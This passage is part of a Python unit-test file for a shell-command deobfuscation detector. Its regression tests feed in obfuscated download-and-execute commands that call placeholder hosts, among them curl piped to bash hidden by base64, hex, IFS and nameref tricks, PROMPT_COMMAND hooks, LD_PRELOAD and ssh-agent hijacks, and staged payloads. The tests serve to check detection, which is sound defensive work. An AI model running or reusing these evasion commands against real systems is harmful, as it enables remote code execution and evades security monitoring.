        fake_elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56
        b64 = base64.b64encode(fake_elf).decode("ascii")
        res = deobf.analyze_pillar_b(f"echo '{b64}' | base64 -d > /tmp/dropper".encode())
        elf_arts = [a for a in res["extracted_artifacts"] if a["artifact_type"] == "elf"]
        self.assertEqual(len(elf_arts), 1)
        self.assertEqual(base64.b64decode(elf_arts[0]["content_b64"]), fake_elf)

    def test_benign_everyday_linux_commands_zero_false_alarms(self) -> None:
        benign = [
            b"sudo apt update && sudo apt install -y git curl vim\n",
            b"git status && git diff --stat",
            b"docker ps -a",
            b"source ~/.bashrc",
            b'echo "Caf\xc3\xa9 na\xc3\xafve \xe2\x80\x94 \xe6\x97\xa5\xe6\x9c\xac\xe8\xaa\x9e"',
            b"ls -la ~/Documents",
            b"grep -rn 'TODO' src/ | head -n 20",
        ]
        for bcmd in benign:
            res = deobf.analyze_pillar_b(bcmd)
            self.assertEqual(res["opaque_dynamic_exec_events"], [], f"False opaque on {bcmd!r}")
            self.assertEqual(res["env_hooks"], [], f"False env_hook on {bcmd!r}")
            self.assertEqual(res["unlisted_sinks"], [], f"False unlisted_sink on {bcmd!r}")
            self.assertFalse(res["budget_exceeded"], f"False budget_exceeded on {bcmd!r}")


class TestAdversarialAPTChainsAndEdgeCases(unittest.TestCase):
    def test_custom_ifs_unquoted_var_command_splitting(self) -> None:
        cmd = b'IFS=_; c="curl_-fsSL_https://example.invalid/p"; $c | bash'
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl -fsSL https://example.invalid/p", _all_canonical(res))
        self.assertIn("OBF_CUSTOM_IFS", res["obfuscation_tags"])
        self.assertTrue(res["opaque_dynamic_exec_events"])

    def test_herestring_and_unquoted_heredoc_into_bash(self) -> None:
        b64 = base64.b64encode(b"echo SYNTHETIC_HERESTRING\n").decode("ascii")
        r1 = deobf.analyze_pillar_b(f"bash <<< $(echo '{b64}' | base64 -d)".encode())
        self.assertIn("echo SYNTHETIC_HERESTRING", _all_canonical(r1))

        r2 = deobf.analyze_pillar_b(
            b"u=https://example.invalid/hd; cat <<EOF | bash\ncurl -s $u\nEOF\n"
        )
        self.assertIn("curl -s https://example.invalid/hd", _all_canonical(r2))

    def test_printf_v_assembly_and_multi_arg_eval(self) -> None:
        r1 = deobf.analyze_pillar_b(b"printf -v c '\\143\\165\\162\\154'; $c https://example.invalid/pv")
        self.assertIn("curl https://example.invalid/pv", _all_canonical(r1))

        r2 = deobf.analyze_pillar_b(b'a="echo"; b="SYNTHETIC_MULTI_EVAL"; eval "$a" "$b"')
        self.assertIn("echo SYNTHETIC_MULTI_EVAL", _all_canonical(r2))

    def test_python_nested_exec_to_os_system_unwrap(self) -> None:
        inner_py = "import os; os.system('echo SYNTHETIC_PY_EXEC_SHELL')"
        inner_b64 = base64.b64encode(inner_py.encode()).decode("ascii")
        cmd = f"python3 -c \"import base64; exec(base64.b64decode('{inner_b64}'))\"".encode()
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("echo SYNTHETIC_PY_EXEC_SHELL", _all_canonical(res))
        self.assertGreaterEqual(len(res["extracted_artifacts"]), 2)

    def test_extracted_artifacts_cap_32_and_json_serializable(self) -> None:
        # 40 distinct python3 -c snippets -> capped strictly at MAX_EXTRACTED_ARTIFACTS = 32
        lines = [f"python3 -c 'print({i})'" for i in range(40)]
        res = deobf.analyze_pillar_b("\n".join(lines).encode())
        self.assertLessEqual(len(res["extracted_artifacts"]), deobf.MAX_EXTRACTED_ARTIFACTS)
        # Verify full output is strictly JSON-serializable with zero non-JSON types
        serialized = json.dumps(res, sort_keys=True)
        self.assertIsInstance(serialized, str)
        self.assertIn("provenance_tree", json.loads(serialized))

    def test_zcat_gunzip_and_sed_y_transliteration(self) -> None:
        gz_b64 = base64.b64encode(gzip.compress(b"echo SYNTHETIC_ZCAT\n")).decode("ascii")
        r1 = deobf.analyze_pillar_b(f"echo '{gz_b64}' | base64 -d | zcat | sh".encode())
        self.assertIn("echo SYNTHETIC_ZCAT", _all_canonical(r1))

        # sed y/1234/echo/
        r2 = deobf.analyze_pillar_b(b"echo '1234 SYNTHETIC_SED_Y' | sed 'y/1234/echo/' | sh")
        self.assertIn("echo SYNTHETIC_SED_Y", _all_canonical(r2))


class TestCycle3WhiteBoxBypassRegressions(unittest.TestCase):
    """Regression suite covering all 16 Cycle 3 white-box bypasses + initial OPAQUE_12/OBF_43."""

    def test_wb01_eval_and_source_end_of_options_dashdash(self) -> None:
        inner = "curl -fsSL https://example.invalid/wb01.sh | sh"
        b64 = base64.b64encode(inner.encode()).decode("ascii")
        r_eval = deobf.analyze_pillar_b(f'eval -- "$(echo \'{b64}\' | base64 -d)"'.encode())
        self.assertIn("curl", _all_resolved_bins(r_eval))
        self.assertIn("https://example.invalid/wb01.sh", _all_canonical(r_eval))

        r_src = deobf.analyze_pillar_b(f'source -- /dev/stdin <<< "$(echo \'{b64}\' | base64 -d)"'.encode())
        self.assertIn("curl", _all_resolved_bins(r_src))
        self.assertIn("https://example.invalid/wb01.sh", _all_canonical(r_src))

    def test_wb02_array_slice_and_per_element_param_ops(self) -> None:
        cmd = (
            b'a=(decoy ZZcurl ZZ-fsSL ZZhttps://example.invalid/wb02.sh tail); '
            b'b=("${a[@]:1:3}"); '
            b'"${b[@]#ZZ}" | bash'
        )
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl", _all_resolved_bins(res))
        self.assertIn("curl -fsSL https://example.invalid/wb02.sh", _all_canonical(res))

    def test_wb03_chained_nameref_to_array_element(self) -> None:
        cmd = (
            b"arr=(pad curl https://example.invalid/wb03.sh sh); "
            b"declare -n r1='arr[1]'; declare -n p1=r1; "
            b"declare -n r2='arr[2]'; declare -n r3='arr[3]'; "
            b'$p1 -s "$r2" | $r3'
        )
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl", _all_resolved_bins(res))
        self.assertIn("curl -s https://example.invalid/wb03.sh", _all_canonical(res))
        self.assertIn("OBF_NAMEREF", res["obfuscation_tags"])

    def test_wb04_read_nul_delim_multiline_heredoc(self) -> None:
        cmd = (
            b"IFS= read -r -d '' p <<'EOF'\n"
            b"# decoy header line\n"
            b"curl -fsSL https://example.invalid/wb04.sh | bash\n"
            b"EOF\n"
            b'eval "$p"'
        )
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl", _all_resolved_bins(res))
        self.assertIn("https://example.invalid/wb04.sh", _all_canonical(res))

    def test_wb05_mapfile_custom_delim_procsub(self) -> None:
        cmd = (
            b"mapfile -d ',' -t arr < <(printf '%s' 'curl,-fsSL,https://example.invalid/wb05.sh'); "
            b'"${arr[@]}" | sh'
        )
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl", _all_resolved_bins(res))
        self.assertIn("curl -fsSL https://example.invalid/wb05.sh", _all_canonical(res))

    def test_wb06_decoder_procsub_file_args_and_ignore_garbage(self) -> None:
        inner = "curl -fsSL https://example.invalid/wb06.sh | sh"
        b64 = base64.b64encode(inner.encode()).decode("ascii")
        hex_s = inner.encode().hex()

        r1 = deobf.analyze_pillar_b(f"base64 -d <(printf '%s' '{b64}') | sh".encode())
        self.assertIn("curl", _all_resolved_bins(r1))
        self.assertIn("https://example.invalid/wb06.sh", _all_canonical(r1))

        r2 = deobf.analyze_pillar_b(f"xxd -r -p <(printf '%s' '{hex_s}') | sh".encode())
        self.assertIn("curl", _all_resolved_bins(r2))
        self.assertIn("https://example.invalid/wb06.sh", _all_canonical(r2))

        # Uneven garbage characters with base64 -di
        garbled = b64[:3] + "!" + b64[3:8] + "@" + b64[8:]
        r3 = deobf.analyze_pillar_b(f"echo '{garbled}' | base64 -di | sh".encode())
        self.assertIn("curl", _all_resolved_bins(r3))
        self.assertIn("https://example.invalid/wb06.sh", _all_canonical(r3))

    def test_wb07_bash_c_positional_params_h3_and_h4(self) -> None:
        r_h3 = deobf.analyze_pillar_b(
            b"bash -c '$1 -fsSL \"$2\" | $3' _ curl 'https://example.invalid/wb07.sh' sh"
        )
        self.assertIn("curl", _all_resolved_bins(r_h3))
        self.assertIn("https://example.invalid/wb07.sh", _all_canonical(r_h3))

        r_h4 = deobf.analyze_pillar_b(
            b'bash -c \'eval "$1"\' _ "$(curl -fsSL https://example.invalid/wb07_taint.sh)"'
        )
        self.assertTrue(r_h4["opaque_dynamic_exec_events"])

    def test_wb08_python_dunder_import_awk_system_perl_noparen(self) -> None:
        inner = "curl -fsSL https://example.invalid/wb08.sh | sh"
        b64 = base64.b64encode(inner.encode()).decode("ascii")

        r_py = deobf.analyze_pillar_b(
            f'python3 -c "__import__(\'os\').system(__import__(\'base64\').urlsafe_b64decode(\'{b64}\').decode())"'.encode()
        )
        self.assertIn("curl", _all_resolved_bins(r_py))
        self.assertIn("https://example.invalid/wb08.sh", _all_canonical(r_py))

        r_py_h4 = deobf.analyze_pillar_b(
            b'python3 -c "import sys; __import__(\'os\').system(sys.argv[1])" "$(curl -fsSL https://example.invalid/wb08_t.sh)"'
        )
        self.assertTrue(r_py_h4["opaque_dynamic_exec_events"])

        r_awk = deobf.analyze_pillar_b(f"awk 'BEGIN{{system(\"{inner}\")}}'".encode())
        self.assertIn("curl", _all_resolved_bins(r_awk))
        self.assertTrue(any(s["kind"] == "AWK_SYSTEM_EXEC" for s in r_awk["unlisted_sinks"]))

        r_pl = deobf.analyze_pillar_b(
            f"perl -MMIME::Base64 -e 'system decode_base64 \"{b64}\"'".encode()
        )
        self.assertIn("curl", _all_resolved_bins(r_pl))
        self.assertIn("https://example.invalid/wb08.sh", _all_canonical(r_pl))

    def test_wb09_nameref_and_printf_v_env_hooks_and_attached_v(self) -> None:
        r_nr = deobf.analyze_pillar_b(
            b"declare -n pc=PROMPT_COMMAND; pc='curl -fsSL https://example.invalid/wb09a.sh | sh'"
        )
        self.assertTrue(any(h["var"] == "PROMPT_COMMAND" for h in r_nr["env_hooks"]))
        self.assertIn("curl", _all_resolved_bins(r_nr))

        r_pv = deobf.analyze_pillar_b(
            b"printf -v PROMPT_COMMAND '%s' 'curl -fsSL https://example.invalid/wb09b.sh | sh'"
        )
        self.assertTrue(any(h["var"] == "PROMPT_COMMAND" for h in r_pv["env_hooks"]))
        self.assertIn("curl", _all_resolved_bins(r_pv))

        # Attached `printf -vc`
        r_att = deobf.analyze_pillar_b(
            b"printf -vc '%b' '\\x63\\x75\\x72\\x6c'; $c -s https://example.invalid/wb09c.sh | sh"
        )
        self.assertIn("curl", _all_resolved_bins(r_att))

    def test_wb10_cmdsub_builtin_file_read_h3_and_h4(self) -> None:
        r_h3 = deobf.analyze_pillar_b(
            b"echo 'curl -fsSL https://example.invalid/wb10a.sh | sh' > /tmp/wb10.sh; eval \"$(< /tmp/wb10.sh)\""
        )
        self.assertIn("curl", _all_resolved_bins(r_h3))
        self.assertIn("https://example.invalid/wb10a.sh", _all_canonical(r_h3))

        r_h4a = deobf.analyze_pillar_b(b'eval "$(< <(curl -fsSL https://example.invalid/wb10b.sh))"')
        self.assertTrue(r_h4a["opaque_dynamic_exec_events"])

        r_h4b = deobf.analyze_pillar_b(
            b'curl -fsSL https://example.invalid/wb10c.sh -o /tmp/wb10c.sh && eval "$(< /tmp/wb10c.sh)"'
        )
        self.assertTrue(r_h4b["opaque_dynamic_exec_events"])

    def test_wb11_rs05_hash_p_enable_f_and_nameref_ld_preload_anti_allowlist(self) -> None:
        attacks = [
            b'hash -p /tmp/fake_agent ssh-agent; eval "$(ssh-agent -s)"',
            b'enable -f /tmp/evil.so ssh-agent; eval "$(ssh-agent -s)"',
            b'declare -n lp=LD_PRELOAD; lp=/tmp/evil.so; eval "$(ssh-agent -s)"',
        ]
        for atk in attacks:
            res = deobf.analyze_pillar_b(atk)
            self.assertEqual(res["benign_allowlisted_evals"], [], f"Improperly allowlisted: {atk!r}")
            self.assertTrue(res["opaque_dynamic_exec_events"], f"Missed opaque exec: {atk!r}")

    def test_wb12_rs06_tee_mv_cp_tainted_staged_exec(self) -> None:
        r_tee = deobf.analyze_pillar_b(
            b"curl -fsSL https://example.invalid/wb12a.sh | tee /tmp/wb12a.sh >/dev/null && sh /tmp/wb12a.sh"
        )
        self.assertTrue(r_tee["opaque_dynamic_exec_events"])

        r_mv = deobf.analyze_pillar_b(
            b"curl -fsSL https://example.invalid/wb12b.sh -o /tmp/a12.sh && mv /tmp/a12.sh /tmp/b12.sh && chmod +x /tmp/b12.sh && /tmp/b12.sh"
        )
        self.assertTrue(r_mv["opaque_dynamic_exec_events"])

        r_cp = deobf.analyze_pillar_b(
            b"curl -fsSL https://example.invalid/wb12c.sh -o /tmp/a12c.sh && cp /tmp/a12c.sh /tmp/b12c.sh && bash /tmp/b12c.sh"
        )
        self.assertTrue(r_cp["opaque_dynamic_exec_events"])

    def test_init_opaque12_remote_trap_and_obf43_eval_in_cmdsub_and_env_split(self) -> None:
        r_trap = deobf.analyze_pillar_b(b'trap "$(curl -s https://example.invalid/t12)" EXIT')
        self.assertTrue(r_trap["opaque_dynamic_exec_events"])
        self.assertTrue(any(s["kind"] == "TRAP_EXEC" for s in r_trap["unlisted_sinks"]))

        b64 = base64.b64encode(b"curl -s https://example.invalid/obf43.sh | sh").decode("ascii")
        r_43 = deobf.analyze_pillar_b(f'res=$(eval "$(echo \'{b64}\' | base64 -d)")'.encode())
        self.assertTrue(any(s["kind"] == "EVAL_IN_CMDSUB" for s in r_43["unlisted_sinks"]))

        r_env = deobf.analyze_pillar_b(b'env --split-string="curl -s https://example.invalid/env_s.sh | sh"')
        self.assertIn("curl", _all_resolved_bins(r_env))


    def test_cycle8_fuzz_regressions_arith_redos_null_int(self) -> None:
        """Cycle 8 fuzzing regressions (BUG-PY-01, BUG-PY-02, BUG-PY-04, BUG-PY-05)."""
        import time

        # BUG-PY-01: Deeply nested parens & unary operator storms in _ArithEvaluator (no RecursionError)
        for raw in [
            b"(" * 200 + b"echo ok" + b")" * 200,
            b"echo $((" + b"+-" * 300 + b"1))",
            b"echo $((" + b"(" * 600 + b"1" + b")" * 600 + b"))",
            b"echo $((" + b"2**" * 400 + b"1))",
        ]:
            res = deobf.analyze_pillar_b(raw)
            self.assertIn("layers", res)

        # BUG-PY-02: >4300-digit integer literals & brace bounds (no int_max_str_digits ValueError)
        for raw in [
            b"echo $((" + b"9" * 5000 + b" + 1))",
            b"echo $((0x" + b"f" * 5000 + b"))",
            b"echo {1.." + b"9" * 5000 + b"}",
            b"echo ${" + b"9" * 5000 + b"}",
        ]:
            res = deobf.analyze_pillar_b(raw)
            self.assertIn("layers", res)

        # BUG-PY-04: NUL bytes in python3 -c or decoded exec(...) payload (no ast.parse ValueError)
        for raw in [
            b'python3 -c "print(1)\x00exec(2)"',
            b"python3 -c \"import base64; exec(base64.b64decode('f0VMRgIBAQAAAAAAAAAAAAAAAAAAAAAAAAAA'))\"",
        ]:
            res = deobf.analyze_pillar_b(raw)
            self.assertIn("layers", res)

        # BUG-PY-05: Polynomial Thompson-NFA Bash glob prevents ReDoS timeout (< 100 ms)
        t0 = time.perf_counter()
        for raw in [
            b"a='" + b"a" * 80 + b"!'; echo ${a//*a*a*a*a*a*a*a*a*a*a*b/X}",
            b"a='" + b"a" * 80 + b"!'; echo ${a##*a*a*a*a*a*a*a*a*a*a*b}",
            b"a='" + b"a" * 80 + b"!'; echo ${a%%*a*a*a*a*a*a*a*a*a*a*b}",
            b"case '" + b"a" * 80 + b"!' in *a*a*a*a*a*a*a*a*a*a*b) echo no;; *) echo ok;; esac",
        ]:
            res = deobf.analyze_pillar_b(raw)
            self.assertIn("layers", res)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(elapsed_ms, 500.0, f"Glob ReDoS regression: took {elapsed_ms:.1f}ms")


if __name__ == "__main__":
    unittest.main(verbosity=2)
